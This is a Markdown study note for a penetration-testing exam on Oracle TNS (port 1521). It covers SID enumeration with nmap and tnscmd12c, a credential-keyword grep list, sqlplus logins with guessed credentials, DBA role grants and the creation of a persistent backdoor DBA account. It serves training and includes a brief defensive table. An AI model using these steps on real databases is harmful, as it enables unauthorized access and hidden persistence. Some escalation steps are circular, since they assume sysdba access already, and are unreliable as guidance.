```markdown
---
tags:
  - cpts
  - penetration-testing
  - oracle-tns
date: "2023-10-17"
status: complete
difficulty: intermediate
---

# Oracle TNS - Port 1521, SID enumeration, privilege escalation

> **🎯 Objective:** Understand how to enumerate and exploit Oracle TNS services on port 1521 for privilege escalation.

---

## 📋 Overview

Oracle TNS (Transparent Network Substrate) is a protocol used by Oracle databases. Enumerating the service can reveal valuable information such as database SIDs, which can be leveraged for further exploitation.

**Key Concepts:**
- Oracle TNS
- SID enumeration
- Privilege escalation

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -p 1521 --script oracle-tns-version <TARGET_IP>
```

### Service-Specific Enumeration
```bash
tnscmd12c list -h <TARGET_IP> -port 1521
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `tnsnames.ora` / `listener.ora` | Configuration files containing database SIDs and connection details |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Weak or default credentials | Compromise of database access | High |
| Unrestricted network access to TNS listener | Exposure to lateral movement and privilege escalation | Medium |

### Misconfiguration Checklist
- [ ] Weak or default passwords for Oracle accounts
- [ ] Insecure network configurations allowing unrestricted access

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Enumerate SIDs and Connect
```bash
tnscmd12c list -h <TARGET_IP> -port 1521
sqlplus system/<PASSWORD>@<SID>
```

### Attack Vector 2: Privilege Escalation via DBA Role
```bash
sqlplus / as sysdba
grant dba to <USER>;
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
sqlplus system/<PASSWORD>@<SID>
grant dba to <USER>;
```

### Persistence & Lateral Movement
```bash
sqlplus / as sysdba
create user <PERSIST_USER> identified by <PASS>;
grant dba to <PERSIST_USER>;
exit;
```

---

## 🗺️ Exam Mental Model

```text
Oracle TNS -> Port 1521 -> SID Enumeration -> Privilege Escalation via DBA Role
```

> [!SUCCESS] Oracle TNS Rule of Thumb
> Always check for default credentials and misconfigured network access when targeting Oracle TNS services.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Weak or default credentials | Monitor failed login attempts | Enforce strong password policies |
| Unrestricted network access | Network segmentation | Restrict inbound traffic to necessary ports |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use `tnscmd12c` for SID enumeration.
> 2. Granting the DBA role can escalate privileges in Oracle databases.
> 3. Secure network configurations are crucial to prevent unauthorized access.

---

## 🔗 Related Topics

- [[Oracle SQL Injection]]
- [[Database Security]]
- [[Network Segmentation]]

---

## 🧪 Practice

- [ ] HTB Room: Oracle
- [ ] CTF Challenge: TNS Enumeration
- [ ] Reproduce exploit manually without tools
```

---